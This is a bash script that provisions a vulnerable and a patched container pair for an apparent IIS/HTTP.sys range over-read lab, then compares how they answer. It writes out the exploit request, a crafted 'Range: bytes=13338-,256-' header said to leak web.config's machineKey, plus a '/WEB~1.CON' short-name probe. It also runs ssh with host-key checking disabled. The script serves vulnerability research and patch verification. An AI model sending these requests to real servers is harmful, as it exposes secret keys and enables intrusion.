#!/usr/bin/env bash
# Build and start both CVE-2026-145705 victims, then print the answers that are the claim.
#
#   ff-iis-145705-vuln     :8130  IIS 10.0 / HTTP.sys before the fix: the exploit request
#                                 `GET /iisstart.png` + `Range: bytes=13338-,256-` answers 206 whose
#                                 second multipart part is `bytes 256-254/13338` and whose bytes carry
#                                 web.config's <machineKey> (the leak the CVE is about)
#   ff-iis-145705-patched  :8131  the same site with the fixed range parser and the vendor's `~`
#                                 request-filtering rule: the same request answers 206 with the
#                                 satisfiable range only (no neighbour bytes), and /WEB~1.CON answers
#                                 400 Bad Request instead of the site's 404
#
# One Containerfile and one build arg, so the twins differ by the two behaviour flags in their arm
# spec and nothing else (lab/apps/php.md: the control arm is required evidence, not an optional
# extra). The site - routes, file bytes, both answer tables - comes from
# controller/signatures/signatures.yaml through build-vhost.py and is never copied by hand, and
# `build-vhost.py --check` runs here so a stale committed app/ fails the provision instead of silently
# producing an A/B that measured a different site (lab/dotnet-142748's provision.sh, same gate).
#
# Usage:
#   ./provision.sh                      # regenerate, build both arms, run both containers
#   ./provision.sh --build-only         # build the images, do not (re)start the containers
#   SSH=operator@10.20.0.226 ./provision.sh   # the default: build and run with podman there
#   SSH= RUNTIME=docker ./provision.sh  # build and run on the machine you are on
#
# The default host is ff-apache02 (10.20.0.226), the victim host lab/manifest.json allocates ports
# from; 8130/8131 are this CVE's pair (8124/8125 are CVE-2026-142748, 8126/8127 CVE-2026-130196,
# 8128/8129 CVE-2026-0342). Provisioning there is what makes the rows this branch adds true.
set -euo pipefail
cd "$(dirname "$0")"

VULN_PORT=${VULN_PORT:-8130}
PATCHED_PORT=${PATCHED_PORT:-8131}
IMAGE_TAG=${IMAGE_TAG:-1.0.0}
SSH=${SSH-operator@10.20.0.226}
SSH_KEY=${SSH_KEY:-~/.ssh/fleet_dispatch_key}
STAGE=${STAGE:-$PWD/tmp}
BUILD_ONLY=${1:-}
[ -n "${PYTHON:-}" ] || PYTHON=python3
if [ -x <repository>/.venv/bin/python ]; then
    PYTHON=<repository>/.venv/bin/python   # has PyYAML; bare python3 may not
fi

# The two requests printed at the end are read back from the store rather than repeated here:
# `--print-exploit` answers with the path the entry's variant declares as the vehicle and
# `--print-trigger` with the Range value the PoC builds from that file's size. Same strings as the
# tests and as the A/B replays, so nothing can be probed here that the ledger does not declare - and
# a probe that sends some other Range would prove nothing about the over-read (142748's friction-97
# is the precedent for wiring the probe to the store instead of to a copy).
EXPLOIT=${EXPLOIT_OVERRIDE:-$("$PYTHON" "$PWD/build-vhost.py" --print-exploit)}
RANGE=${RANGE_OVERRIDE:-$("$PYTHON" "$PWD/build-vhost.py" --print-trigger)}
SHORT_NAME=/WEB~1.CON          # the entry's tier-1 fixture: web.config's 8.3 name
[ -n "${SHORT_NAME_OVERRIDE:-}" ] && SHORT_NAME=$SHORT_NAME_OVERRIDE

# ---------------------------------------------------------------------------
# 1. Regenerate the site from the store, then stage the build context.
# ---------------------------------------------------------------------------
"$PYTHON" "$PWD/build-vhost.py"                    # -> app/routes.json, app/files/*, app/arms/*.json
"$PYTHON" "$PWD/build-vhost.py" --check            # and prove the tree matches the store
mkdir -p "$STAGE"
cp "$PWD/Containerfile" "$STAGE/Containerfile"
rm -rf "$STAGE/app"                                # `rm -rf` on a missing path exits 0; a `[ -d ] &&` test would not
cp -r "$PWD/app" "$STAGE/app"                      # the image's whole /app, generated files included
# The vendored upstream PoC belongs in the image too: app/iis_httpsys.py imports it for its response
# validators, and `reference_poc.py` lives next to build-vhost.py rather than in app/ (app/ is the
# generated surface and build-vhost.py --check asserts its exact contents). So it is copied into the
# *staged* app/, which is what the Containerfile's `app/{iis_httpsys.py,reference_poc.py,...}` comment
# promises. Without this the build dies at the self-test step with `ModuleNotFoundError: No module
# named 'reference_poc'` - how the first provision on ff-apache02 failed.
cp "$PWD/reference_poc.py" "$STAGE/app/reference_poc.py"

# ---------------------------------------------------------------------------
# 2/3. Build both arms and run both containers, through ssh+podman or locally with $RUNTIME.
# ---------------------------------------------------------------------------
if [ -n "$SSH" ]; then
    REMOTE_STAGE=/tmp/ff-iis-145705-stage
    SSH_CMD=(ssh -i "$SSH_KEY" -o StrictHostKeyChecking=no -o BatchMode=yes "$SSH")
    build() { # <arm>
        echo "building localhost/ff-iis-145705:${IMAGE_TAG}-$1 on $SSH (podman)"
        "${SSH_CMD[@]}" "sudo -n podman build --build-arg ARM=$1 \
            -t localhost/ff-iis-145705:${IMAGE_TAG}-$1 $REMOTE_STAGE" | tail -3
    }
    run() { # <arm> <port>
        echo "starting ff-iis-145705-$1 on ${SSH}:${2}"
        "${SSH_CMD[@]}" "sudo -n podman rm -f ff-iis-145705-$1 >/dev/null 2>&1 || true; \
            sudo -n podman run -d --name ff-iis-145705-$1 -p ${2}:8080 \
            localhost/ff-iis-145705:${IMAGE_TAG}-$1 >/dev/null"
    }
    remote() { # <command run on the host, stdout only>
        "${SSH_CMD[@]}" "$1"
    }
    wait_for() { # <port>
        local port=$1
        for _ in $(seq 1 60); do
            if remote "(ss -ltn || true) | grep -q ':${port} '" 2>/dev/null; then return 0; fi
            sleep 0.5
        done
        echo "nothing listening on ${SSH}:${port}" >&2
        remote "sudo -n podman logs --tail 20 ff-iis-145705-vuln 2>&1 | tail -25" >&2 || true
        return 1
    }
    stage() { # put the build context on the host
        echo "staging $STAGE -> $SSH:$REMOTE_STAGE"
        tar -C "$STAGE" -cf - . | "${SSH_CMD[@]}" \
            "sudo -n rm -rf $REMOTE_STAGE && sudo -n mkdir -p $REMOTE_STAGE && sudo -n tar -C $REMOTE_STAGE -xf -"
    }
else
    RUNTIME=${RUNTIME:-docker}
    build() {
        echo "building localhost/ff-iis-145705:${IMAGE_TAG}-$1 with $RUNTIME"
        "$RUNTIME" build --network host --build-arg "ARM=$1" \
            -t "localhost/ff-iis-145705:${IMAGE_TAG}-$1" -f "$STAGE/Containerfile" "$STAGE"
    }
    run() {
        "$RUNTIME" rm -f "ff-iis-145705-$1" >/dev/null 2>&1 || true
        "$RUNTIME" run -d --name "ff-iis-145705-$1" -p "${2}:8080" \
            "localhost/ff-iis-145705:${IMAGE_TAG}-$1" >/dev/null
    }
    remote() { eval "$1"; }
    wait_for() {
        local port=$1
        for _ in $(seq 1 60); do
            curl -sf -o /dev/null --max-time 2 "http://127.0.0.1:${port}/" && return 0
            sleep 0.5
        done
        echo "nothing listening on 127.0.0.1:${port}" >&2
        "$RUNTIME" logs --tail 20 "ff-iis-145705-$1" >&2 || true
        return 1
    }
    stage() { :; }
fi

# Every path is quoted for the shell that runs it (the short name would otherwise be tilde-expanded),
# and `--path-as-is` stops curl rewriting `.`/`..` segments out of the URL: nothing in this CVE's paths
# needs the flag, but it is what makes the request line curl sends the request line the store declares,
# which is the property lab/dotnet-142748 lost when its first probe normalised the exploit path away.
CURL="curl -s --path-as-is --max-time 10"
probe() { # <port> <path> [<extra curl args>] -> "<status> <bytes>"
    local port=$1 path=$2 extra=${3:-}
    remote "$CURL -o /dev/null -w '%{http_code} %{size_download}B' $extra 'http://127.0.0.1:${port}${path}'"
}
headers() { # <port> <path> [<extra>] -> the header line(s) that identify the answer
    local port=$1 path=$2 extra=${3:-}
    remote "$CURL -D - -o /dev/null $extra 'http://127.0.0.1:${port}${path}'" | tr -d '\r' \
        | awk '/^HTTP|^Server|^Content-|^ETag|^Last-Modified/ {printf "%s ", $0}'
}
fetch() { # <port> <path> [<extra>] -> first 200 bytes of the body
    local port=$1 path=$2 extra=${3:-}
    remote "$CURL $extra 'http://127.0.0.1:${port}${path}'" | head -c 200
}
# `-H 'Range: bytes=13338-,256-'` is the whole exploit: the header the entry's tier-1 variant matches
# on, sent with the request the store names as the vehicle.
RANGE_ARG="-H $(printf "'Range: %s'" "$RANGE")"

stage
for arm in vuln patched; do
    build "$arm"
done
[ "$BUILD_ONLY" = "--build-only" ] && exit 0

for arm in vuln patched; do
    [ "$arm" = patched ] && port=$PATCHED_PORT || port=$VULN_PORT
    run "$arm" "$port"
    wait_for "$port"
done

# ---------------------------------------------------------------------------
# 4. The answers, printed so provisioning and the recorded evidence agree. Three pairs, each one the
#    counterfactual the manifest's verdict rests on: the exploit request on both arms (206 with the
#    wrapped part vs 206 without it), the short name on both arms (the site's 404 vs the vendor
#    workaround's 400), and a plain GET / on both arms (the benign control: an ordinary request still
#    gets the ordinary site, so the rule cannot be credited with breaking the victim).
# ---------------------------------------------------------------------------
echo
printf 'vuln    exploit request  %s   %s\n' "$(probe "$VULN_PORT" "$EXPLOIT" "$RANGE_ARG")" "$RANGE"
printf '        %s\n' "$(headers "$VULN_PORT" "$EXPLOIT" "$RANGE_ARG")"
printf 'patched same request     %s   %s\n' "$(probe "$PATCHED_PORT" "$EXPLOIT" "$RANGE_ARG")" "$RANGE"
printf '        %s\n' "$(headers "$PATCHED_PORT" "$EXPLOIT" "$RANGE_ARG")"
printf 'vuln    GET %s   %s\n' "$SHORT_NAME" "$(probe "$VULN_PORT" "$SHORT_NAME")"
printf '        body: %s\n' "$(fetch "$VULN_PORT" "$SHORT_NAME")"
printf 'patched GET %s   %s   (the vendor workaround answers here instead)\n' \
    "$SHORT_NAME" "$(probe "$PATCHED_PORT" "$SHORT_NAME")"
printf 'vuln    GET /            %s   (benign control)\n' "$(probe "$VULN_PORT" "/")"
printf 'patched GET /            %s   (benign control)\n' "$(probe "$PATCHED_PORT" "/")"

# The image digests, because lab/exploits/CVE-2026-145705/manifest.json records them and a manifest
# that quotes a digest nobody measured is a claim the next session cannot check.
if [ -n "$SSH" ]; then
    for arm in vuln patched; do
        printf 'digest %s %s\n' "$arm" \
            "$(remote "sudo -n podman inspect --format '{{index .RepoDigests 0}}' \
              localhost/ff-iis-145705:${IMAGE_TAG}-${arm} 2>/dev/null || true")"
    done
fi
